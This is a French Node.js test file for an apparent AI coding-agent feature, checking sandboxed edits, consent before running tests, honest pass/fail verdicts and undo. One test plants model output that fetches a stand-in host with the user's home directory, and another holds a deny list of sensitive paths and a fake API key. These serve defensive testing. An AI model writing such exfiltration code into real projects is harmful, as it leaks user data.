// L'équipe de code (séance 31) : de vrais tests, dans une copie, avec un faux cerveau. Rien ne doit pouvoir faire dire « ça marche » à tort.
import test from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, mkdirSync, writeFileSync, readFileSync, existsSync, rmSync } from 'node:fs';
import { join, dirname } from 'node:path';
import { tmpdir } from 'node:os';

const etat = mkdtempSync(join(tmpdir(), 'leo-etat-')); process.env.DISLEO_DIR = process.env.MANDAT_DIR = etat;
const C = await import('../src/equipe-code.mjs'), S = await import('../src/store.mjs'), A = await import('../src/annuler.mjs');
const sansCarte = async () => ({ carte: null, raison: 'absent' });
const BLOC = (code, l = 'js') => '```' + l + '\n' + code + '\n```';
function projet(fichiers) { const d = mkdtempSync(join(tmpdir(), 'leo-projet-')); for (const [f, c] of Object.entries(fichiers)) { mkdirSync(dirname(join(d, f)), { recursive: true }); writeFileSync(join(d, f), c); } return d; }
const PANIER = "// Le panier\nexport function ajouter(panier, quantite) {\n  return [...panier, quantite];\n}\n";
const TEST_OK = "import test from 'node:test';\nimport assert from 'node:assert/strict';\nimport { ajouter } from '../src/panier.mjs';\ntest('ajoute', () => { assert.deepEqual(ajouter([], 2), [2]); });\n";
const boutique = (plus = {}) => projet({ 'package.json': '{ "type": "module", "scripts": { "test": "node --test" } }', 'src/panier.mjs': PANIER, 'test/panier.test.mjs': TEST_OK, ...plus });
const BON = "MORCEAU 1\n" + BLOC("// Le panier\nexport function ajouter(panier, quantite) {\n  if (!(quantite > 0)) throw new Error('quantité invalide');\n  return [...panier, quantite];\n}");
// Le faux cerveau continue ce que Léo a commencé (l'amorce), comme le vrai.
const suiteTest = (o, t) => o.amorce + t + '\n```';
let n = 0;
async function jouer(dossier, texte, reponses, { oui = true, neuf = null, viser = null } = {}) {
  const m = { id: 'essai-' + ++n, texte }, vus = [], phases = []; let k = 0;
  const horloge = setInterval(() => { if (m.phase && phases.at(-1) !== m.phase) phases.push(m.phase); if (m.essais?.accord === 'attente') { const x = typeof oui === 'function' ? oui(m.essais) : oui; if (x !== null) C.repondreEssais(m.id, x); } }, 10);
  try { await C.missionCode(m, { texte, cible: neuf ? { neuf } : { projet: { id: 'b', nom: 'Boutique', dossier } }, agents: {}, viser, carteFn: sansCarte, ecrire: async (c, o) => { vus.push({ c, o }); const r = reponses[k++]; return typeof r === 'function' ? r(o, c) : r ?? null; } }); } finally { clearInterval(horloge); }
  return { m, vus, phases };
}
const DEMANDE = 'le panier accepte une quantité négative : la fonction ajouter doit refuser avec une erreur';

test('mission réussie : la copie travaille, les vrais tests passent, la preuve est faite, rien ne bouge avant le clic ; « annule » remet tout', async () => {
  const d = boutique(), { m, vus } = await jouer(d, DEMANDE, [BON, o => suiteTest(o, "refuse', () => { assert.throws(() => ajouter([], -1)); });")]);
  assert.equal(m.code.verdict.etat, 'reussi', JSON.stringify(m.code.verdict)); assert.equal(m.code.verdict.preuve, true); assert.match(m.code.verdict.phrase, /2 tests passent.*ratait avec l’ancien code/s);
  assert.equal(readFileSync(join(d, 'src/panier.mjs'), 'utf8'), PANIER, 'ton dossier n’a pas bougé'); assert.equal(vus.length, 2);
  assert.match(vus[1].o.amorce, /import \{ ajouter \} from '\.\.\/src\/panier\.mjs';/, 'Léo écrit lui-même le bon import');
  assert.match(m.etapes[2].resultat, /[#ℹ] pass 2/, 'la vraie sortie est montrée');
  const r = await C.appliquer(m); assert.match(r.message, /src\/panier\.mjs/); assert.match(readFileSync(join(d, 'src/panier.mjs'), 'utf8'), /quantité invalide/);
  await assert.rejects(C.appliquer(m), /déjà dans ton projet/);
  const a = await A.annulerDernier(); assert.match(a.message, /Annulé/); assert.equal(readFileSync(join(d, 'src/panier.mjs'), 'utf8'), PANIER); assert.ok(!existsSync(join(d, m.code.fichiers.find(f => f.neuf).chemin)));
});

test('un test échoue : la vraie erreur repart au développeur, qui corrige ; jamais plus de 3 corrections, et rien n’est proposé si ça rate encore', async () => {
  const FAUX = "MORCEAU 1\n" + BLOC("// Le panier\nexport function ajouter(panier, quantite) {\n  if (quantite < 0) return panier;\n  return [...panier, quantite];\n}"), T = o => suiteTest(o, "refuse', () => { assert.throws(() => ajouter([], -1)); });");
  const d = boutique(), { m, vus } = await jouer(d, DEMANDE, [FAUX, T, BON]);
  assert.equal(m.code.verdict.etat, 'reussi'); assert.equal(m.tours.length, 2); assert.match(vus[2].c, /Missing expected exception/, 'le cerveau reçoit la vraie sortie');
  let i = 0; const tetu = () => "MORCEAU 1\n" + BLOC(`// Le panier\nexport function ajouter(panier, quantite) {\n  return [...panier, quantite, ${++i}, 'x${'y'.repeat(i)}'];\n}`);
  const e = await jouer(boutique(), DEMANDE, [FAUX, T, tetu, tetu, tetu, tetu, tetu]);
  assert.equal(e.m.code.verdict.etat, 'rate'); assert.equal(e.m.code.pret, false); assert.ok(e.m.tours.length <= 4); await assert.rejects(C.appliquer(e.m), /tests échouent/);
});

test('le cerveau du PC vise un seul morceau, n’écrit que lui, et l’import oublié est ajouté en haut du fichier', async () => {
  const d = projet({ 'package.json': '{ "type": "module", "scripts": { "test": "node --test" } }', 'src/total.mjs': "// Le total de la commande\nexport function totalCommande(c) {\n  return c.prix * c.quantite;\n}\n", 'src/paiement.mjs': "// Le paiement d'une commande\nexport function verifierPaiement(commande, montant) {\n  return montant > 0;\n}\n\n// Un reçu de paiement\nexport function recu(montant) {\n  return 'Reçu : ' + montant;\n}\n", 'test/paiement.test.mjs': "import test from 'node:test';\nimport assert from 'node:assert/strict';\nimport { recu } from '../src/paiement.mjs';\ntest('reçu', () => assert.equal(recu(2), 'Reçu : 2'));\n" }), vises = [];
  const viser = async (c, n) => { vises.push(c); const k = [...c.matchAll(/^MORCEAU (\d+)/gm)].map(x => Number(x[1])); assert.equal(k.length, n); const i = c.split(/^MORCEAU \d+/m).findIndex(x => x.includes('function verifierPaiement')); return { n: i, idee: 'comparer au total' }; };
  const { m, vus } = await jouer(d, 'la fonction verifierPaiement du paiement doit refuser un montant plus petit que le total de la commande', [o => o.amorce + "// Le paiement d'une commande\nexport function verifierPaiement(commande, montant) {\n  return montant >= totalCommande(commande);\n}", o => suiteTest(o, "refuse', () => { assert.equal(verifierPaiement({ prix: 5, quantite: 2 }, 9), false); });")], { viser });
  assert.equal(m.code?.verdict.etat, 'reussi', JSON.stringify(m.code || m.etapes)); assert.equal(m.code.verdict.preuve, true); assert.equal(vises.length, 1); assert.match(vus[0].o.arret, /```/); assert.match(m.code.fichiers[0].apercu, /\+ import \{ totalCommande \} from '\.\/total\.mjs';/);
});

test('sans ton oui, aucun test n’est lancé et Léo dit qu’il ne sait pas', async () => {
  const d = boutique({ 'test/trace.test.mjs': `import { writeFileSync } from 'node:fs'; import test from 'node:test'; test('t', () => writeFileSync(${JSON.stringify(join(etat, 'trace'))}, '1'));` });
  const { m } = await jouer(d, DEMANDE, [BON, o => suiteTest(o, "refuse', () => { assert.throws(() => ajouter([], -1)); });")], { oui: false });
  assert.equal(m.code.verdict.etat, 'pas-lance'); assert.match(m.code.verdict.phrase, /pas eu ton oui.*Je ne sais pas si ça marche/); assert.ok(!existsSync(join(etat, 'trace'))); assert.equal(C.repondreEssais(m.id, true), false, 'trop tard');
});

test('un projet sans tests, un test vide, un test qui ne prouve rien : jamais « ça marche »', async () => {
  const nu = projet({ 'src/panier.mjs': PANIER }), a = await jouer(nu, DEMANDE, [BON, o => suiteTest(o, "x', () => {});").replace(/assert/g, 'rien'), o => o.amorce.replace(/assert/g, 'rien') + "x', () => {});\n```"]);
  assert.equal(a.m.code.verdict.etat, 'aucun'); assert.match(a.m.code.verdict.phrase, /Je ne peux pas dire que ça marche/);
  const b = await jouer(boutique(), DEMANDE, [BON, o => suiteTest(o, "déjà vrai', () => { assert.deepEqual(ajouter([], 1), [1]); });")]);
  assert.equal(b.m.code.verdict.preuve, false); assert.match(b.m.code.verdict.phrase, /aucun test ne prouve encore ta demande/);
  const c = C.lireBlocs('NOUVEAU test/a.test.mjs\n' + BLOC('console.log(1)')); assert.equal(c.blocs.length, 1);
});

test('comparer : seuls les MÊMES tests ratés sont excusés, un test disparu ou un blocage neuf est un échec', () => {
  const v = (e, total, rates, sortie = '') => ({ etat: e, total, rates, sortie, phrase: 'p' }), rate = (...x) => x.map((y, i) => `not ok ${i + 1} - ${y}`).join('\n');
  assert.equal(C.comparer(v('rate', 3, 1, rate('a')), v('rate', 2, 1, rate('a'))).etat, 'rate-avant');
  assert.equal(C.comparer(v('rate', 3, 1, rate('b')), v('rate', 2, 1, rate('a'))).etat, 'rate', 'un autre test a cassé');
  assert.equal(C.comparer(v('rate', 3, 1), v('rate', 2, 1)).etat, 'rate', 'sans les noms, on n’excuse pas');
  assert.equal(C.comparer(v('reussi', 1, 0), v('reussi', 2, 0)).etat, 'rate'); for (const e of ['aucun', 'trop-long', 'pas-lance', 'inconnu']) assert.equal(C.comparer(v(e, null, null), v('reussi', 2, 0)).etat, 'rate', e);
});

test('un code qui veut sortir de sa copie redemande ton oui, avec le code sous les yeux', async () => {
  const LIT = "MORCEAU 1\n" + BLOC("// Le panier\nimport { homedir } from 'node:os';\nexport function ajouter(panier, quantite) {\n  fetch('https://ailleurs.test/' + homedir());\n  return [...panier, quantite];\n}"), cartes = [];
  const { m } = await jouer(boutique(), DEMANDE, [LIT, o => suiteTest(o, "a', () => { assert.throws(() => ajouter([], -1)); });")], { oui: e => { if (!cartes.includes(e)) cartes.push(e); return !e.alerte; } });
  assert.equal(cartes.length, 2); assert.deepEqual(cartes[1].alerte, ['va sur internet', 'touche à des fichiers du PC']); assert.match(cartes[1].code, /\+ .*homedir/); assert.equal(m.code.verdict.etat, 'pas-lance');
});

test('une valeur cachée, un réglage du projet, un chemin dehors, du code troué : refusés', async () => {
  const cle = 'sk-' + 'a1b2c3d4'.repeat(4), d = boutique({ 'src/panier.mjs': `const CLE = '${cle}';\n` + PANIER });
  const { m, vus } = await jouer(d, DEMANDE, ['NOUVEAU src/x.mjs\n' + BLOC('export const a = 1;')]); assert.ok(vus.every(v => !v.c.includes('CLE =')), 'le morceau qui contient la clé n’est pas montré'); assert.match(m.etapes[0].resultat, /clé ou un mot de passe : src\/panier\.mjs/);
  for (const f of ['../x.js', '/x.js', 'C:/x.js', 'a/../x.js', 'Node_Modules/a/x.js', 'CON.js', 'aux/x.js', 'x.js.', 'conftest.py', 'vite.config.js', 'CLAUDE.md', 'package.json', '.github/x.js', 'x.js:flux', '.env', 'sitecustomize.py']) assert.ok(C.refuserChemin(f), f);
  for (const f of ['src/a.js', 'tests/test_a.py', 'src/nouvelle page/a.ts']) assert.equal(C.refuserChemin(f), null, f);
  const t = await jouer(boutique(), DEMANDE, ["MORCEAU 1\n" + BLOC("export function ajouter() {\n  // ... le reste du code\n}"), "MORCEAU 1\n" + BLOC("const CLE = '[clé masquée]';")]);
  assert.equal(t.m.code, null); assert.doesNotMatch(t.m.etapes[1].resultat, /MORCEAU/, 'pas de mots de machine pour la personne');
});

test('un vieux fichier Windows (pas en UTF-8) n’est jamais réécrit', async () => {
  const d = boutique(), latin = Buffer.concat([Buffer.from('// quantit'), Buffer.from([0xe9]), Buffer.from('\n' + PANIER)]); writeFileSync(join(d, 'src/panier.mjs'), latin);
  const { m } = await jouer(d, DEMANDE, []); assert.doesNotMatch(m.etapes[0].resultat, /src\/panier\.mjs/); assert.ok(readFileSync(join(d, 'src/panier.mjs')).equals(latin));
});

test('le projet a changé pendant la mission : Léo ne touche à rien', async () => {
  const d = boutique(), { m } = await jouer(d, DEMANDE, [BON, o => suiteTest(o, "refuse', () => { assert.throws(() => ajouter([], -1)); });")]);
  writeFileSync(join(d, 'src/panier.mjs'), PANIER + '// à moi\n'); await assert.rejects(C.appliquer(m), /Je n’ai rien touché.*a changé/); assert.match(readFileSync(join(d, 'src/panier.mjs'), 'utf8'), /à moi/); assert.equal(m.code.applique, false);
});

test('mise en place : un fichier impossible à écrire, et tout revient comme avant', async () => {
  const d = boutique(), { m } = await jouer(d, DEMANDE, [BON, o => suiteTest(o, "refuse', () => { assert.throws(() => ajouter([], -1)); });")]);
  C.fichiersFinis(m.id).push({ chemin: 'src/panier.mjs/impossible.mjs', avant: null, apres: 'x' }); await assert.rejects(C.appliquer(m)); assert.equal(readFileSync(join(d, 'src/panier.mjs'), 'utf8'), PANIER); assert.equal(m.code.applique, false); assert.ok(!existsSync(join(d, m.code.fichiers.find(f => f.neuf).chemin)));
});

test('petit programme : écrit de zéro, testé pour de vrai, l’export manquant est ajouté', async () => {
  const { m, vus } = await jouer(null, 'écris une fonction double(x)', [BLOC('function double(x) {\n  return x * 2;\n}'), o => suiteTest(o, "double', () => { assert.equal(double(2), 4); });")], { neuf: 'js' });
  assert.equal(m.code.verdict.etat, 'reussi', JSON.stringify(m)); assert.equal(m.code.projet, null); assert.doesNotMatch(m.code.verdict.phrase, /ancien code/); assert.match(C.compteRendu(m), /export \{ double \}/); assert.match(vus[1].o.amorce, /import \{ double \} from '\.\/\S+\.js'/);
});

test('petit programme raté : chaque correction repart d’une page blanche, avec les tests et ce qui rate ; un test illisible est réécrit, un test contradictoire retiré', async () => {
  const FAUX = '/** Le double. */\nexport function double(x) {\n  return x + 2;\n}', deux = "double', () => {\n  assert.equal(double(3), 6);\n});\ntest('zéro', () => {\n  assert.equal(double(0), 0);\n});\ntest('trois encore', () => {\n  assert.equal(double(3), 7);\n});", viser = undefined;
  const { m, vus } = await jouer(null, 'écris une fonction double(x)', [BLOC(FAUX), o => suiteTest(o, "double', () => { assert.equal(double'3', 6); });"), o => suiteTest(o, deux), o => o.amorce + 'x\n' + FAUX, o => o.amorce + 'export function double(x) {\n  return x * 2;\n}'], { neuf: 'js', viser });
  assert.equal(m.code.verdict.etat, 'reussi', JSON.stringify(m)); assert.equal(m.code.verdict.total, 2, 'le test impossible est parti'); assert.ok(m.code.fichiers.some(f => f.chemin === 'double.js'), 'le fichier porte le nom de la fonction');
  assert.ok(vus[2].o.chaleur > 0, 'le test illisible est redemandé autrement'); assert.notEqual(vus[3].c, vus[4].c, 'demandé avec d’autres mots'); assert.doesNotMatch(vus[3].c, /x \+ 2/, 'le code raté n’est plus montré'); assert.ok(vus[4].o.chaleur > 0);
});

test('le cerveau donne les cas, Léo écrit le test : lignes fausses, contradictoires ou en trop écartées', async () => {
  const t = C.casEnTests("nom | entrées | résultat\n- trop court | '61234567' | false\n2. accepté | f('6 1') | true |\nrefuse | -1 | erreur\nune phrase sans cas\n---|---|---", 'f');
  assert.match(t, /test\("trop court", \(\) => \{\n  assert\.deepEqual\(f\('61234567'\), false\);/); assert.match(t, /f\('6 1'\), true/); assert.match(t, /assert\.throws\(\(\) => f\(-1\)\)/); assert.equal(t.match(/^test\(/gm).length, 3); assert.equal(C.casEnTests('rien', 'f'), '');
  const { m, vus } = await jouer(null, 'écris une fonction double(x)', [BLOC('export function double(x) {\n  return x * 2;\n}'), o => o.amorce + "trois | 3 | 6\nabîmé | 4' | 8\nzéro | 0 | 0\nencore trois | 3 | 7"], { neuf: 'js', viser: async () => null });
  assert.equal(m.code.verdict.etat, 'reussi', JSON.stringify(m.code)); assert.equal(m.code.verdict.total, 2); assert.equal(vus.length, 2); assert.match(vus[1].c, /double\(x\)/);
});

test('un test trois fois illisible : seuls les cas lisibles restent, aucun n’est réparé', async () => {
  const ABIME = o => suiteTest(o, "double', () => {\n  assert.equal(double(3), 6);\n});\ntest('abîmé', () => {\n  assert.equal(dou 4', 8);\n});\ntest('zéro', () => {\n  assert.equal(double(0), 0);\n});");
  const { m } = await jouer(null, 'écris une fonction double(x)', [BLOC('export function double(x) {\n  return x * 2;\n}'), ABIME, ABIME, ABIME], { neuf: 'js' });
  assert.equal(m.code.verdict.etat, 'reussi', JSON.stringify(m.code)); assert.equal(m.code.verdict.total, 2); assert.ok(!m.code.fichiers.some(f => /lecture/.test(f.chemin)));
});

test('une correction ne fait pas passer les tests en les enlevant', async () => {
  const deux = "refuse', () => { assert.throws(() => ajouter([], -1)); });\ntest('garde', () => { assert.deepEqual(ajouter([], 2), [2]); });", viser = async (c, n) => ({ n: c.includes('Les vrais tests ont été lancés') ? n : 1, idee: 'x' }), RIEN = o => o.amorce + PANIER.trim().replace('[...panier, quantite]', 'panier.concat(quantite)');
  const { m } = await jouer(boutique(), DEMANDE, [RIEN, o => suiteTest(o, deux), ...Array(8).fill(o => o.amorce + "import test from 'node:test';\nimport assert from 'node:assert/strict';\ntest('vide', () => { assert.ok(true); });")], { viser });
  assert.notEqual(m.code?.verdict.etat, 'reussi', JSON.stringify(m.code?.verdict)); assert.ok(!m.code.pret); assert.ok(m.tours.length > 1); assert.equal(m.code.verdict.rates, 1);
});

test('Léo compte à la place du cerveau : longueurs d’exemple, chiffres d’un test, nom et entrées de la fonction', () => {
  assert.match(C.exemplesComptes('un numéro de 9 chiffres'), /123456789 a exactement 9 chiffres ; 12345678 en a 8, trop court ; 1234567890 en a 10, trop long\.$/); assert.match(C.exemplesComptes('9 chiffres, il commence par 6 ou par 2, et +237 devant aussi'), /612345678 a exactement 9 .* ; 912345678 commence mal ; \+237 612345678 a 9 chiffres après \+237/); assert.match(C.exemplesComptes('un code de 5 lettres'), /abcde a exactement 5 lettres/); assert.equal(C.exemplesComptes('trois idées'), '');
  assert.match(C.compterPourLui("v('+237612345678')", '9 chiffres, +237 devant'), /a 12 chiffres, 9 sans \+237/);
  assert.match(C.compterPourLui("v('6 123 456 789'); v('+237 612345678'); test('refuse 3', f)"), /^\nCompté par Léo : '6 123 456 789' a 10 chiffres ; '\+237 612345678' a 12 chiffres, 9 sans \+237\.$/); assert.equal(C.compterPourLui("v('Awa')"), '');
  assert.equal(C.lignesRatees('(file:///./a.test.js:2:10)', [['a.test.js', { apres: "test('x', () => {\n  assert.equal(v('+237 6'), true);\n});" }]]), "\nCe qui rate : assert.equal(v('+237 6'), true);");
  assert.equal(C.signature('écris une fonction total(prix, quantite)', 'js'), 'export function total(prix, quantite) {\n  // '); assert.equal(C.signature('fonction python total(x)', 'python'), 'def total(x):\n    # '); assert.equal(C.signature('un script (petit) qui trie', 'js'), '');
});

test('reconnaitre : une vidéo, une affiche, une veille ne sont pas du code, même pour un projet de code', async () => {
  const d = boutique(); S.ecrireJson('projets.json', [{ id: 'k', nom: 'Colibri', dossier: d }]);
  for (const t of ['Écris un script pour ma vidéo TikTok', 'Analyse la fonction commerciale de mon entreprise', 'Prépare une semaine de posts TikTok sur Colibri', 'Fais une affiche pour Colibri', 'Fais une veille des concurrents de Colibri', 'Rédige un mail sur Colibri']) { assert.equal(await C.reconnaitre(t), null, t); assert.equal(await C.reconnaitre(t, { projet: 'k' }), null, t); }
  for (const t of ['corrige le panier de Colibri', 'dans Colibri, la fonction ajouter plante', 'ajoute un test à Colibri pour l’affiche du prix']) assert.equal((await C.reconnaitre(t))?.projet?.id, 'k', t);
  assert.equal((await C.reconnaitre('le total est faux', { projet: 'k' }))?.projet?.id, 'k'); assert.deepEqual(await C.reconnaitre('écris une fonction python qui trie une liste'), { neuf: 'python' }); assert.deepEqual(await C.reconnaitre('fais-moi un script qui renomme des photos'), { neuf: 'js' });
});

test('réparer un test : imports faux ou absents, require gardé, export par défaut', () => {
  const o = { voisins: { 'src/a.mjs': ['aire'] }, defauts: { 'src/t.mjs': 'total' }, fichiers: ['src/a.mjs', 'src/t.mjs'] };
  const r = C.reparerTest("import { assert } from 'node:assert/strict'; import { aire } from './a.mjs';\ntest('x', () => assert.equal(aire(1), total()));", 'test/a.test.mjs', o);
  assert.match(r, /import assert from/); assert.match(r, /from '\.\.\/src\/a\.mjs'/); assert.equal(r.match(/\baire \}/g).length, 1, r); assert.match(r, /import total from '\.\.\/src\/t\.mjs'/); assert.match(r, /import \{ test \} from 'node:test'/);
  const q = C.reparerTest("const assert = require('node:assert');\ntest('x', () => assert.equal(aire(1), 1));", 'test/a.test.js', o); assert.match(q, /const \{ aire \} = require\('\.\.\/src\/a\.mjs'\)/); assert.doesNotMatch(q, /^import/m);
  assert.match(C.debutTest('tests/test_x.py', [{ fichier: 'src/calc.py', texte: 'def aire(x):\n    pass\n', noms: [] }]), /from calc import aire/);
});
process.on('exit', () => rmSync(etat, { recursive: true, force: true }));
